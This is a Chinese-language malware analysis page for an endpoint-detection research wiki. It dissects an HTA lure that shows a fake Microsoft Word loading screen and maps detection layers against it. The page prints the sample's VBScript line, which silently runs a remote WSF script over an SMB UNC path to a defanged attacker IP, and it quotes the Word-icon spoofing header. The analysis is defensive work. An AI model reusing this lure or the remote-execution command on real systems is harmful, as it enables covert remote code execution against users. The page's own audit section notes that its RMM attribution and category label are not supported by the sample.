---
title: "Windows 2026-04 SimpleHelp 合法 RMM 滥用 Document.hta（高仿 Word 图标加载动画 + UNC 远程执行 run.wsf 实样）"
type: sample_analysis
track: 其他用户行为诱骗
platform: Windows
family: "SimpleHelp-RMM-Abuse"
sha256: b0caf70b59a8de975ee97cc9b230b5e61331a138b3310377f4fad8c14a556d9b
first_seen: "2026-04-23"
source_pool: live_malwarebazaar
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\b0caf70b59a8de97\\b0caf70b59a8de975ee97cc9b230b5e61331a138b3310377f4fad8c14a556d9b.hta"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\b0caf70b59a8de975ee97cc9b230b5e61331a138b3310377f4fad8c14a556d9b.zip"
attack_surface: ["hta_lotl_execution", "unc_smb_remote_script"]
coercion_mechanisms: ["fake_office_loading_lure", "document_masquerade"]
evasion_techniques: ["winword_icon_spoofing", "silent_wscript_selfclose"]
solvable_layers: ["SG", "HSDR", "page-tagger", "3B-Agent"]
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: rat_loader_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# Windows 2026-04 SimpleHelp 合法 RMM 滥用 Document.hta（高仿 Word 图标加载动画 + UNC 远程执行 run.wsf 实样）

> **实测定位**：Wave 38 真实在野样本个体深度逆向剖析（样本二进制已永久落盘并经字节级 SHA-256 校验，服务于评审委员会手法比例统计与端侧四层防御可解决率实证）。

## 1. 样本身份与本地落盘台账

| 字段 | 实测核验值 |
|---|---|
| **样本 SHA-256** | `b0caf70b59a8de975ee97cc9b230b5e61331a138b3310377f4fad8c14a556d9b` |
| **原始交付文件名 / 归档** | `Document.hta` |
| **归属家族 / 赛道** | `SimpleHelp-RMM-Abuse` / **高危权限诱导**（`Windows`） |
| **首次捕获 / 归档日期** | `2026-04-23`（来源：`live_malwarebazaar`） |
| **实测样本大小** | `1,079` 字节 |
| **本地落盘路径（永久留存）** | [b0caf70b59a8de975ee97cc9b230b5e61331a138b3310377f4fad8c14a556d9b.hta](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/b0caf70b59a8de97/b0caf70b59a8de975ee97cc9b230b5e61331a138b3310377f4fad8c14a556d9b.hta) |
| **本地归档路径** | [b0caf70b59a8de975ee97cc9b230b5e61331a138b3310377f4fad8c14a556d9b.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/b0caf70b59a8de975ee97cc9b230b5e61331a138b3310377f4fad8c14a556d9b.zip) |
| **父级事件档案** | [[[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控]] |

## 2. 核心发现摘要

2026-04-23 在野捕获的 **`SimpleHelp` 商业远控（RMM）** 滥用前置载荷 `Document.hta`（1,079 字节）——本库实证落盘的**第 4 类被黑产滥用的商业合法 RMM 工具**（继 `ConnectWise ScreenConnect`、`AteraAgent`、`AnyDesk` 之后）。HTA 精准借用本地 `Office16\WINWORD.EXE` 作为窗口图标并渲染蓝色旋转圈“Opening Document... Please wait while Microsoft Office loads your document.”稳住用户，同时在 `Window_OnLoad` 中静默通过 SMB UNC 路径执行远端 **`wscript //B \\144[.]126[.]148[.]231\share\run[.]wsf`** 并立即 `Self.Close` 关闭窗口销毁视觉痕迹。

## 3. 逆向与静态结构实证

- 高仿真 Office 外壳：`<HTA:APPLICATION APPLICATIONNAME="Microsoft Word" ICON="C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE" ...>` 搭配 Segoe UI 与微软蓝 `#0078` 加载动效，窗口外观与正版 Office 启动页高度一致。
- 无落地 SMB 远程脚本链：VBScript 调用 `CreateObject("WScript.Shell").Run "wscript //B \\144[.]126[.]148[.]231\share\run[.]wsf", 0`（`//B` 静默无报错、`0` 隐藏窗口），直接从公网裸 IP 共享目录拉取并执行二阶段 `SimpleHelp` 合法 RMM 安装脚本，落地后仅留合法商业签名远控进程。
- 即时自毁窗口：执行指令后立刻 `Self.Close`，使受害者以为文档打开失败或闪退，降低报警意愿。

## 4. 完整诱导与攻击链还原

鱼叉邮件附带伪装 Word 文档的 `Document.hta` -> 双击由 `mshta.exe` 呈现 Word 加载动画 -> 后台静默借 SMB 远程运行 `144[.]126[.]148[.]231` 上的 `run.wsf` -> 安装合法签名 `SimpleHelp` RMM 客户代理建立持久商业远控。

## 5. 端侧四层防御可解决性映射（面向评审委员会）

- **可解决层级**：`SG`, `HSDR`, `page-tagger`, `3B-Agent`
- **攻击面标签**：`Windows-HTA-LivingOffTheLand`, `Windows-Commercial-RMM-Abuse`, `Windows-UNC-SMB-Remote-Script`
- **诱导心理机制**：`fake-microsoft-word-loading-spinner`, `office-document-masquerade`
- **对抗逃逸特征**：`winword-exe-icon-spoofing`, `unc-smb-remote-wsf-execution`, `wscript-silent-batch-mode`, `immediate-self-close`
- **分层落地判定**：`SG` 针对 `.hta` 冒用 `WINWORD.EXE` 图标 + `WScript.Shell` 调用公网裸 IP UNC 路径（`\\<公网IP>\...`）零误报判黑；`HSDR` 在 `mshta.exe` 派生 `wscript.exe` 访问外网 SMB/445 端口或随后静默安装商业 RMM 时立即阻断；`page-tagger` 识别虚假 Office 加载弹窗；`3B-Agent` 串联“非白名单邮件来源 -> HTA -> 商业 RMM 静默装机”全链定性。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, page-tagger, 3B-Agent` — HTA 为纯明文，WScript.Shell 调用与 UNC 原始 IP 远程脚本执行字符串完整可见，SG 可通过静态特征直接命中。
- **落盘二进制精确校验**：`SHA-256 = b0caf70b59a8de975ee97cc9b230b5e61331a138b3310377f4fad8c14a556d9b` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/b0caf70b59a8de97/b0caf70b59a8de975ee97cc9b230b5e61331a138b3310377f4fad8c14a556d9b.hta)

**实证复核摘要**：该 HTA 为字节级核验的高仿 Word 文档加载动画诱饵，静默调起 UNC 路径上的远程 WSF（原始 IP 直连），具备典型 loader/dropper 行为。样本内未见 SimpleHelp/RMM 二进制或相关字符串，RMM 滥用链条归因仅来自缺失的父事件，静态证据边界需据此改写。

**本地磁盘实测证据锚点**：
- HTA 以 “Microsoft Office Document” 为标题，伪造 WINWORD.EXE 图标与旋转加载动画，Window_OnLoad 中调用 WScript.Shell 执行 `wscript //B \\144[.]126[.]148[.]231\share\run.wsf` 后立即 Self.Close
- 文件 1079 字节、printable_ratio=1.0 且 SHA-256 与 MD 一致，为完全明文 HTML/VBScript，无加密或混淆层

**自查纠偏记录（较旧版报告修正项）**：
- 目录分类为高危权限诱导，但本阶段无 UAC/权限同意或无障碍引导界面，实测行为为纯文档诱饵投递器（loader），与权限诱导界面无直接对应
<!-- CLAUDE_AUDIT_END -->
